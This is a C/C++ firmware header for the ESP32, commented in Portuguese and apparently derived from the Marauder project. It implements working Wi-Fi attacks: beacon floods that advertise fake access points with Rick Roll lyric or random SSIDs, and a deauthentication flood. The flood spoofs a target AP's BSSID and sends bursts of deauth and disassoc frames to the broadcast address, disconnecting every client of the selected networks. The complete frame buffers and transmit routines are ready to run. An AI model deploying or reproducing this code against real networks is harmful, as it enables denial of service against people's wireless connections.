#pragma once
#include "config.h"

#if FEATURE_WIFI
#include <WiFi.h>
#include <esp_wifi.h>
#include <esp_wifi_types.h>

// ══════════════════════════════════════════════════════════
//  overflow_attack_wifi.h — Ataques 802.11 (Marauder-based)
//
//  REWRITE COMPLETO — Bugs críticos corrigidos:
//    1. attackInit() não chama esp_wifi_init() duplo (causava panic)
//    2. Offsets do beacon frame 802.11 corrigidos (IEEE 802.11-2020)
//    3. Callback promíscuo registrado ANTES de ligar modo promíscuo
//    4. FreeRTOS task no Core 0 — ataques rodam sem travar o display
//
//  Tipos de ataque:
//    ATTACK_BEACON_RICKROLL — 8 APs falsos com letra de música
//    ATTACK_BEACON_RANDOM   — 30 SSIDs aleatórios (canais 1/6/11)
//    ATTACK_DEAUTH_FLOOD    — Desautentica clientes de APs alvo
// ══════════════════════════════════════════════════════════

// ── Tipos de ataque ───────────────────────────────────────
enum AttackType {
  ATTACK_NONE = 0,
  ATTACK_BEACON_RICKROLL,
  ATTACK_BEACON_RANDOM,
  ATTACK_DEAUTH_FLOOD
};

static volatile AttackType currentAttack    = ATTACK_NONE;
static volatile int         attackCount      = 0;
static volatile uint8_t     attackChannel    = 1;

// ── FakeAP struct ─────────────────────────────────────────
struct FakeAP {
  char    ssid[33];
  uint8_t mac[6];
  uint8_t channel;
};

#define MAX_FAKE_APS 30
static FakeAP fakeAPs[MAX_FAKE_APS];
static int    fakeAPCount = 0;

// ── RickRoll SSIDs ────────────────────────────────────────
static const char* rickRollSSIDs[] = {
  "01 Never gonna give you up",
  "02 Never gonna let you down",
  "03 Never gonna run around",
  "04 and desert you",
  "05 Never gonna make you cry",
  "06 Never gonna say goodbye",
  "07 Never gonna tell a lie",
  "08 and hurt you"
};
static const int rickRollCount = 8;

// ═══════════════════════════════════════════════════════════
//  FRAMES 802.11 — Offsets corretos (IEEE 802.11-2020)
//
//  Beacon Frame Layout:
//    [0-1]   Frame Control (0x80 0x00)
//    [2-3]   Duration      (0x00 0x00)
//    [4-9]   DA            (FF:FF:FF:FF:FF:FF = broadcast)
//    [10-15] SA            (source/AP MAC)
//    [16-21] BSSID         (= SA para AP)
//    [22-23] Seq-Ctl       (será incrementado)
//    [24-31] Timestamp     (8 bytes, pode ser 0)
//    [32-33] Beacon Intv   (0x64 0x00 = 100 TU = ~102ms)
//    [34-35] Capability    (0x31 0x04 = ESS + WEP-off)
//    [36]    SSID IE Tag   (0x00)
//    [37]    SSID Length
//    [38..]  SSID Data
//    [38+len] Supported Rates IE + DS Param IE
// ═══════════════════════════════════════════════════════════

// Beacon header fixo (36 bytes) — SSID IE começa no offset 36
static const uint8_t BEACON_HDR[36] = {
  // Frame Control: Management, Beacon
  0x80, 0x00,
  // Duration
  0x00, 0x00,
  // DA: Broadcast
  0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF,
  // SA (sobrescrito depois)
  0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
  // BSSID (sobrescrito depois = SA)
  0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
  // Seq-Ctl (sobrescrito depois)
  0x00, 0x00,
  // Timestamp (8 bytes zeros — AP real usa uptime, mas zeros funcionam)
  0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
  // Beacon Interval: 100 TU
  0x64, 0x00,
  // Capability Info: ESS, Short Preamble, Short Slot Time
  0x31, 0x04
};

// Supported Rates IE + DS Parameter Set IE
static const uint8_t BEACON_TAIL[] = {
  // Supported Rates (IE 0x01)
  0x01, 0x08, 0x82, 0x84, 0x8B, 0x96, 0x24, 0x30, 0x48, 0x6C,
  // DS Parameter Set (IE 0x03) — canal sobrescrito
  0x03, 0x01, 0x06
};
#define BEACON_TAIL_LEN 13

// Buffer de montagem (36 hdr + 2 SSID IE + 32 SSID max + tail)
static uint8_t beaconBuf[36 + 2 + 32 + BEACON_TAIL_LEN];

// ─────────────────────────────────────────────────────────
//  Deauth Frame Layout:
//    [0-1]   Frame Control (0xC0 0x00 = Deauth)
//    [2-3]   Duration      (0x00 0x00)
//    [4-9]   DA            (client MAC ou FF:FF:FF:FF:FF:FF)
//    [10-15] SA            (BSSID do AP alvo)
//    [16-21] BSSID         (= SA)
//    [22-23] Seq-Ctl       (incrementado a cada envio)
//    [24-25] Reason Code   (0x07 = Class 3 frame from nonassoc STA)
// ─────────────────────────────────────────────────────────
static uint8_t deauthBuf[26] = {
  0xC0, 0x00,                               // Frame Control: Deauth
  0x00, 0x00,                               // Duration
  0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF,       // DA: broadcast (desautentica TODOS)
  0x00, 0x00, 0x00, 0x00, 0x00, 0x00,       // SA (BSSID alvo — sobrescrito)
  0x00, 0x00, 0x00, 0x00, 0x00, 0x00,       // BSSID (= SA)
  0x00, 0x00,                               // Seq-Ctl (incrementado)
  0x07, 0x00                                // Reason: Class 3 frame
};

// Disassoc Frame — mesmo layout, só muda Frame Control
static uint8_t disassocBuf[26];

// ── Seq-Ctl incremental (evita cache/filtragem) ──────────
static uint16_t _txSeq = 0;
static inline uint16_t nextSeq() {
  _txSeq = (_txSeq + 0x10) & 0xFFF0;  // bits [15:4] = seq, [3:0] = frag=0
  return _txSeq;
}

// ── Callback promíscuo vazio (necessário para tx funcionar) ──
static void IRAM_ATTR emptySnifferCB(void* buf, wifi_promiscuous_pkt_type_t type) {
  // Just to make sure we don't trigger anything weird
  return;
}

// ── Controle de canal ─────────────────────────────────────
static uint8_t _curChannel = 0xFF;

static void attackSetChannel(uint8_t ch) {
  if (ch == _curChannel) return;
  esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
  _curChannel = ch;
}

// ═══════════════════════════════════════════════════════════
//  INIT / STOP — Sem duplo init!
// ═══════════════════════════════════════════════════════════

static bool _attackRunning = false;

static void attackInit() {
  if (_attackRunning) return;

  // Usar WiFi.mode() — gerencia corretamente o estado do driver WiFi
  // (evita esp_wifi_init() duplo que causava panic)
  WiFi.disconnect(true);
  delay(100);
  WiFi.mode(WIFI_STA);  // garante que o stack está running
  delay(50);

  // CRÍTICO: registrar callback ANTES de ligar modo promíscuo
  esp_wifi_set_promiscuous_rx_cb(&emptySnifferCB);

  // Filtrar apenas o necessário para evitar erros de frame não suportado no log
  wifi_promiscuous_filter_t filter;
  filter.filter_mask = WIFI_PROMIS_FILTER_MASK_MGMT | WIFI_PROMIS_FILTER_MASK_DATA;
  esp_wifi_set_promiscuous_filter(&filter);

  esp_wifi_set_promiscuous(true);

  _curChannel    = 0xFF;  // força set no primeiro uso
  _txSeq         = 0;
  _attackRunning = true;

  Serial.println("> Attack: modo promiscuo ativo");
}

static void attackStop() {
  if (!_attackRunning) return;

  esp_wifi_set_promiscuous(false);
  esp_wifi_set_promiscuous_rx_cb(NULL);

  // Volta ao modo STA normal
  WiFi.mode(WIFI_STA);
  _attackRunning = false;
  currentAttack  = ATTACK_NONE;
  attackCount    = 0;

  Serial.println("> Attack: parado");
}

// ═══════════════════════════════════════════════════════════
//  GERAÇÃO DE FAKE APs
// ═══════════════════════════════════════════════════════════

static void generateRandomSSID(char* buf) {
  const char cs[] = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789_-";
  int len = random(6, 16);
  for (int i = 0; i < len; i++) buf[i] = cs[random(sizeof(cs) - 1)];
  buf[len] = '\0';
}

static void buildFakeAPs(AttackType type) {
  fakeAPCount = 0;

  if (type == ATTACK_BEACON_RICKROLL) {
    for (int i = 0; i < rickRollCount && i < MAX_FAKE_APS; i++) {
      strncpy(fakeAPs[i].ssid, rickRollSSIDs[i], 32);
      fakeAPs[i].ssid[32] = '\0';
      fakeAPs[i].channel  = 6;
      fakeAPs[i].mac[0]   = 0x02 | (random(64) << 2);  // unicast, local bit set
      for (int j = 1; j < 6; j++) fakeAPs[i].mac[j] = random(256);
      fakeAPCount++;
    }
  }
  else if (type == ATTACK_BEACON_RANDOM) {
    static const uint8_t mainCh[] = {1, 6, 11};
    for (int i = 0; i < MAX_FAKE_APS; i++) {
      generateRandomSSID(fakeAPs[i].ssid);
      fakeAPs[i].channel  = mainCh[i % 3];
      fakeAPs[i].mac[0]   = 0x02 | ((random(64)) << 2);
      for (int j = 1; j < 6; j++) fakeAPs[i].mac[j] = random(256);
      fakeAPCount++;
    }
  }
}

// ═══════════════════════════════════════════════════════════
//  ENVIO DE FRAMES
// ═══════════════════════════════════════════════════════════

// Monta e transmite um beacon frame completo
static void sendBeacon(const FakeAP& ap) {
  int ssidLen = strlen(ap.ssid);
  if (ssidLen > 32) ssidLen = 32;

  // Montar frame em beaconBuf
  memcpy(beaconBuf, BEACON_HDR, 36);

  // SA e BSSID = MAC do fake AP
  memcpy(&beaconBuf[10], ap.mac, 6);
  memcpy(&beaconBuf[16], ap.mac, 6);

  // Seq-Ctl
  uint16_t sq = nextSeq();
  beaconBuf[22] = sq & 0xFF;
  beaconBuf[23] = (sq >> 8) & 0xFF;

  // SSID IE: tag=0x00, length, data
  beaconBuf[36] = 0x00;           // SSID IE tag
  beaconBuf[37] = (uint8_t)ssidLen;
  memcpy(&beaconBuf[38], ap.ssid, ssidLen);

  // Tail: Supported Rates + DS Param (com canal correto)
  int tailStart = 38 + ssidLen;
  memcpy(&beaconBuf[tailStart], BEACON_TAIL, BEACON_TAIL_LEN);
  beaconBuf[tailStart + 12] = ap.channel;  // DS Param canal

  int frameLen = tailStart + BEACON_TAIL_LEN;

  attackSetChannel(ap.channel);
  esp_wifi_80211_tx(WIFI_IF_STA, beaconBuf, frameLen, true);
}

// Envia deauth + disassoc em rajada para um AP alvo
static void sendDeauth(const uint8_t* apMac, uint8_t channel, uint8_t reason) {
  attackSetChannel(channel);

  memcpy(&deauthBuf[10], apMac, 6);   // SA = BSSID alvo
  memcpy(&deauthBuf[16], apMac, 6);   // BSSID = SA
  deauthBuf[24] = reason;

  memcpy(disassocBuf, deauthBuf, 26);
  disassocBuf[0] = 0xA0;  // Frame Control: Disassoc

  // Rajada de 5 pares deauth+disassoc
  for (int i = 0; i < 5; i++) {
    uint16_t sq = nextSeq();
    deauthBuf[22]   = sq & 0xFF;
    deauthBuf[23]   = (sq >> 8) & 0xFF;
    disassocBuf[22] = deauthBuf[22];
    disassocBuf[23] = deauthBuf[23];

    esp_wifi_80211_tx(WIFI_IF_STA, deauthBuf,   sizeof(deauthBuf),   true);
    esp_wifi_80211_tx(WIFI_IF_STA, disassocBuf, sizeof(disassocBuf), true);
  }
}

// ═══════════════════════════════════════════════════════════
//  TICK — Chamado pela FreeRTOS Task (Core 0)
//  Não bloqueia, não usa delay(). Apenas envia pacotes.
// ═══════════════════════════════════════════════════════════

static void attackTick() {
  AttackType atk = currentAttack;  // leitura volátil

  if (atk == ATTACK_BEACON_RANDOM || atk == ATTACK_BEACON_RICKROLL) {
    for (int i = 0; i < fakeAPCount; i++) {
      sendBeacon(fakeAPs[i]);
      attackCount++;
    }
  }
  else if (atk == ATTACK_DEAUTH_FLOOD) {
    // wifiList e wifiCount são do wifi_tools.h — extern declarations abaixo
    extern WifiEntry wifiList[];
    extern int       wifiCount;
    for (int i = 0; i < wifiCount; i++) {
      if (wifiList[i].selected) {
        sendDeauth(wifiList[i].bssid, wifiList[i].channel, 7);
        attackCount += 10;  // 5 pares por chamada
      }
    }
  }
}

// ═══════════════════════════════════════════════════════════
//  API PÚBLICA — startWiFiAttack / stopWiFiAttack
// ═══════════════════════════════════════════════════════════

static void startWiFiAttack(AttackType type) {
  // Para ataque anterior se existir
  if (_attackRunning) attackStop();

  if (type == ATTACK_NONE) return;

  attackCount = 0;
  attackInit();

  if (type == ATTACK_BEACON_RICKROLL || type == ATTACK_BEACON_RANDOM) {
    buildFakeAPs(type);
  }

  currentAttack = type;
  Serial.printf("> Attack: iniciando tipo %d\n", (int)type);
}

static void stopWiFiAttack() {
  attackStop();
}

#else
// Stubs quando FEATURE_WIFI está desligado
enum AttackType { ATTACK_NONE = 0, ATTACK_BEACON_RICKROLL, ATTACK_BEACON_RANDOM, ATTACK_DEAUTH_FLOOD };
static volatile AttackType currentAttack = ATTACK_NONE;
static volatile int        attackCount   = 0;
struct FakeAP { char ssid[33]; uint8_t mac[6]; uint8_t channel; };
static FakeAP fakeAPs[1];
static int    fakeAPCount = 0;
static void startWiFiAttack(AttackType) {}
static void stopWiFiAttack()            {}
static void attackTick()                {}
#endif
